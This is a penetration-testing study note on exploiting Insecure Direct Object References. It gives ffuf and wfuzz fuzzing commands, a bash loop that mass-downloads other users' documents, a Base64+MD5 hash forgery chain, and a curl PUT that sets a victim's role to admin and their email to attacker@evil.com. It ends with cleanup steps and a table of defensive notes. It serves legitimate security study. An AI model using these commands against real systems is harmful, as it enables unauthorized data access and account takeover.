# 14 — Insecure Direct Object References (IDOR)
> 🏛️ [[🏛️ HOME]]  ·  [[🗂️ WEB_HUB]]

> [!TLDR]
> **WHEN:** Application uses predictable, sequential, or reversible identifiers (UIDs, filenames, UUIDs) in URLs, APIs, or parameters without server-side authorization checks.
>
> **FLOW:** IDENTIFY REFERENCE → TEST SEQUENTIAL VALUES → REVERSE ENCODING/HASHING → MASS ENUMERATE → EXPLOIT (Read/Modify)
>
> **PRIMARY CHECKS:** Burp Intruder, `ffuf`, JavaScript source analysis, Base64/MD5 manipulation
>
> **GOAL:** Bypass access controls to read, modify, or delete data belonging to other users, or escalate privileges via insecure API endpoints.

---

## 🎯 OBJECTIVE

Exploit the absence of server-side authorization checks on object references. By manipulating identifiers (like `?uid=1` or API paths), access unauthorized data (Information Disclosure) or execute privileged actions (Insecure Function Calls) on behalf of other users.

---

# 🔎 01 — DISCOVERY

## Automated

```bash
# Step 1: Discover hidden parameters
ffuf -w /usr/share/seclists/Discovery/Web-Content/burp-parameter-names.txt:FUZZ \
     -u "http://target.com/api.php?FUZZ=test" -mc 200

# Step 2: Fuzz sequential IDs
ffuf -u "http://target.com/profile.php?uid=FUZZ" -w <(seq 1 100) -mc 200 -fs <baseline_size>

# Step 3: Fuzz encoded/hashed parameters
wfuzz -c -z range,1-50 "http://target.com/download.php?contract=FUZZ"
```

## Manual

### Parameter & Endpoint Identification

```text
# Look for object references in:
- URL parameters: ?uid=1, ?file_id=123, ?document=report.pdf
- API paths: /api/users/456, /api/documents/12
- HTTP Headers/Cookies: Cookie: user_id=1
- JSON/XML bodies: {"uid": 1, "role": "employee"}
```

### JavaScript Source Code Analysis

```javascript
// Search frontend code for hidden admin/API functions
// Look for: .ajax(, fetch(, XMLHttpRequest, CryptoJS.

function downloadContract(uid) {
    // Vulnerable: Hash calculation exposed in frontend
    let hash = CryptoJS.MD5(btoa(uid)).toString();
    $.redirect("/download.php", { contract: hash }, "POST");
}
```

> [!CHECK]  
> **Look for:**
> - Sequential numbers that can be incremented/decremented.
> - Base64 strings (A-Z, a-z, 0-9, +, /, =) or MD5 hashes (32 hex chars) that can be reversed.
> - Client-side role checks (e.g., `if (role === 'admin')`) that can be bypassed by modifying cookies or JSON payloads.

---

# 🧭 02 — DECISION TREE

```text
                     OBJECT REFERENCE FOUND
                          │
                          ▼
                 Is the reference sequential/plaintext?
                    │           │
                   YES          NO (Encoded/Hashed)
                    │           │
                    ▼           ▼
              Test Incremental  Reverse Engineer Encoding
              (?uid=2, ?uid=3)  (Base64, MD5, etc.)
                    │           │
                    ▼           ▼
              Access Granted?   Generate valid hash for target
                    │           │
                   YES          YES
                    │           │
                    ▼           ▼
              Information     Test API Endpoint
              Disclosure      (GET /api/users/{uid})
                    │           │
                    ▼           ▼
              Can I modify?   Disclose target UUID/data
              (PUT/POST)            │
                    │               ▼
                   YES        Use disclosed data to modify
                    │         target user's profile/role
                    ▼               │
              Privilege Escalation  ▼
              or Data Mod      Access Granted?
                                      │
                                     YES
                                      │
                                      ▼
                              Mass Enumerate (Scripting)
```

---

# 💥 03 — EXPLOITATION

## Attack Vector 1 — Sequential Parameter Manipulation

> [!WHEN]  
> Object references are plaintext and sequential (e.g., `?uid=1`, `/documents/Invoice_1_09_2021.pdf`).

### CHECK
```bash
# Test incremental values
curl "http://target.com/documents.php?uid=1"
curl "http://target.com/documents.php?uid=2"
```

### EXPLOIT
```bash
# Mass enumeration via Bash
for i in {1..20}; do
    curl -s "http://target.com/documents.php?uid=$i" | grep -oP "\/documents.*?\.pdf" | xargs -I {} wget "http://target.com{}"
done
```

### VERIFY
Check downloaded files or response bodies for data belonging to other users (e.g., different names, emails, or flags).

---

## Attack Vector 2 — Encoded/Hashed Reference Bypass

> [!WHEN]  
> References are obfuscated (e.g., Base64, MD5) but the algorithm is exposed in frontend JavaScript or predictable.

### CHECK
```bash
# Identify pattern
echo "ZmlsZV8xMjMucGRm" | base64 -d
# Output: file_123.pdf
```

### EXPLOIT (Base64 + MD5 Chain)
```bash
# If frontend does: CryptoJS.MD5(btoa(uid)).toString()
# Replicate for target UID (e.g., UID 5)
TARGET_UID="5"
HASH=$(echo -n "$TARGET_UID" | base64 -w 0 | md5sum | tr -d ' -')

# Send request with calculated hash
curl -X POST -d "contract=$HASH" "http://target.com/download.php"
```

### VERIFY
The server accepts the manipulated hash and returns the target user's resource.

---

## Attack Vector 3 — API Information Disclosure to Function Abuse

> [!WHEN]  
> API endpoints require secondary identifiers (like a `uuid`) to modify data, but the `uuid` can be disclosed via a separate GET request.

### CHECK
```bash
# Step 1: Enumerate users to find target UUID
curl -H "Cookie: role=employee" "http://target.com/api.php/profile/5"
# Response: {"uid": 5, "uuid": "a1b2c3d4-...", "role": "employee"}
```

### EXPLOIT
```bash
# Step 2: Use disclosed UUID to modify target user's data
curl -X PUT \
     -H "Content-Type: application/json" \
     -H "Cookie: role=employee" \
     -d '{
         "uid": 5,
         "uuid": "a1b2c3d4-...", 
         "role": "admin",
         "email": "attacker@evil.com"
     }' \
     "http://target.com/api.php/profile/5"
```

### VERIFY
```bash
# Confirm privilege escalation or data modification
curl -H "Cookie: role=employee" "http://target.com/api.php/profile/5"
```

---

## Attack Vector 4 — Session/Cookie IDOR

> [!WHEN]  
> User identity is tracked via cookies or headers without server-side session validation.

### EXPLOIT
```http
GET /profile HTTP/1.1
Host: target.com
Cookie: user_id=1; session=abc123

# Modify to:
Cookie: user_id=2; session=abc123
```

---

# 🧪 04 — VERIFICATION

After exploitation:

```bash
# Verify data belongs to target, not current user
curl -s "http://target.com/api.php/profile/5" | grep "target_user_email@domain.com"

# Verify privilege escalation
curl -s "http://target.com/admin/dashboard" | grep -q "Admin Panel" && echo "ESCALATION SUCCESS"
```

> [!SUCCESS]  
> You have successfully accessed or modified data belonging to a different security principal.

---

# 🧹 05 — CLEANUP

> [!WARNING]  
> If you modified data (PUT/POST) during testing, revert it to avoid disrupting the target environment.

### Action
```bash
# Revert modified profile data
curl -X PUT -H "Content-Type: application/json" \
     -d '{"uid": 5, "uuid": "original-uuid", "role": "employee", "email": "original@email.com"}' \
     "http://target.com/api.php/profile/5"
```

---

# 🗺️ 06 — EXAM MENTAL MODEL

```text
IDOR EXPLOITATION
│
├── Identify Object Reference (URL, API, JSON, Cookie)
├── Is it Plaintext/Sequential? → Test +1/-1 (ffuf/wfuzz)
├── Is it Encoded/Hashed? → Reverse engineer (Base64/MD5)
├── Is it an API? → GET to disclose UUID → PUT to modify
├── Check for Client-Side Role Checks → Bypass via Cookie/JSON
└── Mass Enumerate if high-value data is exposed
```

---

# ⚡ 07 — QUICK REFERENCE

| Goal | Command / Payload |
|---|---|
| Fuzz Sequential IDs | `ffuf -u "http://target/?uid=FUZZ" -w <(seq 1 100)` |
| Decode Base64 | `echo "ZmlsZQ==" \| base64 -d` |
| Encode Base64 | `echo -n "file_2.pdf" \| base64 -w 0` |
| Generate MD5 | `echo -n "string" \| md5sum \| tr -d ' -'` |
| Base64 + MD5 Chain | `echo -n "5" \| base64 -w 0 \| md5sum \| tr -d ' -'` |
| Extract JSON UUID | `curl -s URL \| jq -r '.uuid'` |
| Extract JSON UUID (grep) | `curl -s URL \| grep -oP '"uuid":\s*"\K[^"]*'` |
| Test Role Bypass | Modify `Cookie: role=admin` or JSON `"role":"admin"` |

---

# 🛡️ 08 — DEFENSIVE NOTES

| Attack Vector | Detection | Mitigation |
|---|---|---|
| Sequential IDOR | Rapid sequential requests in access logs | Implement Indirect Object References (random UUIDs) |
| Hash/Encode Bypass | Repeated failed hash validations | Use cryptographically secure, server-side generated tokens |
| API Info Disclosure | High volume of GET requests to `/api/users/*` | Enforce strict server-side authorization on every endpoint |
| Client-Side Role Bypass | Mismatch between session role and requested action | **Never** trust client-provided roles; validate against server session |

---

# 🧠 09 — MUST REMEMBER

> [!ABSTRACT]  
> **IDOR is an authorization failure, not an authentication failure.** The server knows *who* you are, but fails to check *what you are allowed to access*. Always assume that any object reference exposed to the client can be manipulated. If an API requires a `uuid` to modify a profile, your first step should be to find a way to disclose that `uuid` via a less-protected GET endpoint.

> [!TLDR]  
> **1. Find Reference → 2. Test Sequential → 3. Reverse Hash/Encode → 4. Disclose UUID via GET → 5. Modify via PUT/POST → 6. Verify.**

---

---
> [!INFO] 🗂️ Navigation
> Section hub → [[🗂️ WEB_HUB]]  ·  Manual home → [[README]]

